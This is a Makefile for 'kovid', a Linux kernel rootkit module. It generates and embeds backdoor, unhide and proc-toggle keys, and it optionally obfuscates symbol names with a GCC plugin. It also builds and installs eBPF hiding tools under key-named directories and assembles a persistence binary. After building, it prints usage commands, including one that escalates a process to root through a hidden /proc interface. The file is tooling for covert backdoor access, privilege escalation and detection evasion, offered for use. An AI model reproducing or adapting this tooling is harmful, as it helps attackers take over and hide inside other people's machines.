OBJNAME=kovid

# turn off ring buffer debug:
# $ DEPLOY=1 make
ifndef DEPLOY
DEBUG_PR := -DDEBUG_RING_BUFFER
endif

ifdef DISABLE_TASK_VIEW_HOOKS
DISABLE_PR := -DDISABLE_TASK_VIEW_HOOKS
endif
STRIP=$(shell which strip)
LD=$(shell which ld)
AS=$(shell which as)
NM=$(shell which nm)
CTAGS=$(shell which ctags)
JOURNALCTL := $(shell which journalctl)
UUIDGEN := $(shell uuidgen)

# For tests, use hardcoded keys.
ifndef TEST_ENV
BDKEY := 0x$(shell od -vAn -N8 -tx8 < /dev/urandom | tr -d ' \n')
UNHIDEKEY := 0x$(shell od -vAn -N8 -tx8 < /dev/urandom | tr -d ' \n')
PRCKEY := 0x$(shell od -vAn -N8 -tx8 < /dev/urandom | tr -d ' \n')
PRCTIMEOUT := 1200
EBPFHIDEKEY := 0x$(shell od -vAn -N8 -tx8 < /dev/urandom | tr -d ' \n')
else
BDKEY=0x7d3b1cb572f16425
UNHIDEKEY=0x2
PRCKEY=0x3
PRCTIMEOUT := 120
EBPFHIDEKEY=0x7d3b1cb572f16426
endif

ifndef OBFUSCATE
# PROCNAME, /proc/<name> interface.
COMPILER_OPTIONS := -Wall -Wno-vla -DPROCNAME='"$(PROCNAME)"' \
	-DMODNAME='"kovid"' -DKSOCKET_EMBEDDED ${DEBUG_PR} -DCPUHACK \
	-DCPUHACK -DPRCTIMEOUT=$(PRCTIMEOUT) -DUUIDGEN=\"$(UUIDGEN)\" \
	-DJOURNALCTL=\"$(JOURNALCTL)\" ${DISABLE_PR}
else
CC=gcc-12
COMPILER_OPTIONS := -Wall -Wno-vla -DPROCNAME='"$(PROCNAME)"' \
	-DMODNAME='"kovid"' -DKSOCKET_EMBEDDED ${DEBUG_PR} -DCPUHACK \
	-DCPUHACK -DPRCTIMEOUT=$(PRCTIMEOUT) -DUUIDGEN=\"$(UUIDGEN)\" \
	-DJOURNALCTL=\"$(JOURNALCTL)\" ${DISABLE_PR} \
    -fno-inline \
	-fplugin="/usr/local/lib/libKoviDRenameCodeGCCPlugin.so"
endif

EXTRA_CFLAGS := -I$(src)/src -I$(src)/fs ${COMPILER_OPTIONS}

SRC := src/${OBJNAME}.c src/pid.c src/fs.c src/sys.c \
	src/sock.c src/util.c src/vm.c src/crypto.c src/tty.c

EBPF_C_SRC       := tools/ebpf/socket_filter_bpf.c
EBPF_BPF_OBJ     := tools/ebpf/socket_filter_bpf.o
EBPF_MAIN_SRC    := tools/ebpf/main.c
EBPF_USER_BIN    := tools/ebpf/ebpf-kovid

persist=src/persist

$(OBJNAME)-objs = $(SRC:.c=.o)

obj-m := ${OBJNAME}.o

ifndef OBFUSCATE
CC=gcc
endif

all:
	# TODO: Check if we can generate a random PROCNAME, something like:
	# PROCNAME ?= $(shell uuidgen | cut -c1-8)
	$(if $(PROCNAME),,$(error ERROR: PROCNAME is not defined. Please invoke make with PROCNAME="your_process_name"))
	@sed -i "s/\(uint64_t auto_bdkey = \)[^;]*;/\1$(BDKEY);/" src/sock.c
	@sed -i "s/\(uint64_t auto_unhidekey = \)[^;]*;/\1$(UNHIDEKEY);/" src/kovid.c
	@sed -i "s/\(uint64_t auto_prckey = \)[^;]*;/\1$(PRCKEY);/" src/kovid.c
	@sed -i "s/\(uint64_t auto_ebpfhidenkey = \)[^;]*;/\1$(EBPFHIDEKEY);/" tools/ebpf/main.c
	make  -C  /lib/modules/$(shell uname -r)/build M=$(PWD) modules
	@echo "Build complete."
	@echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
	@echo "Build Configuration:"
	@echo "  Kernel version: $(shell uname -r)"
	@echo "  Architecture: $(shell uname -m)"
	@echo "  Compiler: $(shell gcc --version | head -1)"
	@echo -n "  Build mode: "
ifdef DEPLOY
	@echo "RELEASE"
else
	@echo "DEBUG"
endif
ifdef OBFUSCATE
	@echo "  Obfuscation: enabled (gcc-12)"
else
	@echo "  Obfuscation: disabled"
endif
	@echo -n "  ISRA status: "
	@if $(NM) $(SRC:.c=.o) 2>/dev/null | grep -q '\.isra\.'; then \
		echo "WARNING - ISRA clones detected (symbol names altered):"; \
		$(NM) $(SRC:.c=.o) 2>/dev/null | grep '\.isra\.' | awk '{print "    " $$3}'; \
	else \
		echo "none (no .isra. symbols)"; \
	fi
	@echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
	@echo "Module Information:"
	@echo "  Module file: $(OBJNAME).ko"
	@echo "  Proc interface: /proc/$(PROCNAME)"
	@echo "  Timeout: $(PRCTIMEOUT) seconds"
	@echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
	@echo "Cryptographic Keys (save these!):"
	@echo -n "  Backdoor KEY: "
	@echo "$(BDKEY)" | sed 's/0x//'
	@echo -n "  Unhide KEY: "
	@echo "$(UNHIDEKEY)" | sed 's/0x//'
	@echo -n "  Proc toggle KEY: "
	@echo "$(PRCKEY)" | sed 's/0x//'
	@echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
	@echo "Usage Commands:"
	@echo "  Toggle proc UI:    rm -f $(subst 0x,,$(PRCKEY))"
	@echo "  Escalate to root:  echo root > /proc/$(PROCNAME)"
	@echo "  Enable output:     echo output-enable > /proc/$(PROCNAME) && cat /proc/$(PROCNAME)"
	@echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"

$(EBPF_BPF_OBJ): $(EBPF_C_SRC)
	clang -O2 -g -Wall \
		-I/usr/include/x86_64-linux-gnu/ \
		-target bpf \
		-D__TARGET_ARCH_x86 \
		-c $< \
		-o $@ \
		-I./

$(EBPF_USER_BIN): $(EBPF_MAIN_SRC)
	clang -o $@ $< \
	    -I/usr/include \
	    -L/usr/lib64 -lbpf -lelf -lz

build-ebpf: $(EBPF_BPF_OBJ) $(EBPF_USER_BIN)
	@echo "eBPF artifacts built successfully."
	@echo -n "LKM ebpf KEY: "
	@echo "\033[1;37m$(EBPFHIDEKEY)\033[0m" | sed 's/0x//'
install-ebpf: build-ebpf
	@echo "Installing eBPF artifacts into /usr/bin/$(EBPFHIDEKEY)/ ..."
	@sudo mkdir -p /usr/bin/$(EBPFHIDEKEY)
	@sudo mkdir -p /tmp/$(EBPFHIDEKEY)
	@sudo touch /tmp/$(EBPFHIDEKEY)/ebpf_kovid.json
	@sudo cp $(EBPF_BPF_OBJ) /usr/bin/$(EBPFHIDEKEY)/socket_filter_bpf.o
	@sudo cp $(EBPF_USER_BIN) /usr/bin/$(EBPFHIDEKEY)/ebpf-kovid
	@echo "Installed eBPF artifacts into /usr/bin/$(EBPFHIDEKEY)/"
	@echo "eBPF ebpf_kovid.json will be in /tmp/$(EBPFHIDEKEY)"

persist:
	sed -i "s|.lm.sh|${UUIDGEN}.sh|g" $(persist).S
	sed -i "s|.kv.ko|${UUIDGEN}.ko|g" $(persist).S
	$(AS) --64 $(persist).S -statistics -fatal-warnings \
		-size-check=error -o $(persist).o
	$(LD) -Ttext 200000 --oformat binary -o $(persist) $(persist).o

lgtm: persist
	make  -C  /lib/modules/$(shell dpkg --status linux-headers-generic |grep ^Depends| \
		cut -d ":" -f2| sed 's/ linux-headers-//g')/build M=$(PWD) modules

strip:
	$(STRIP) -v -g $(OBJNAME).ko

clang-format:
	clang-format-18 -i src/*.[ch]
	clang-format-18 -i tools/ebpf/*.[ch]

reset-auto:
	@sed -i "s/\(uint64_t auto_bdkey = \)[^;]*;/\10x0000000000000000;/" src/sock.c
	@sed -i "s/\(uint64_t auto_unhidekey = \)[^;]*;/\10x0000000000000000;/" src/kovid.c
	@sed -i "s/\(uint64_t auto_prckey = \)[^;]*;/\10x0000000000000000;/" src/kovid.c
	@sed -i "s/\(uint64_t auto_ebpfhidenkey = \)[^;]*;/\10x0000000000000000;/" tools/ebpf/main.c

clean: reset-auto
	@make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
	@rm -f *.o src/*.o $(persist)
	@echo "Clean."

tags:
	$(CTAGS) -RV src/.

.PHONY: all clean tags
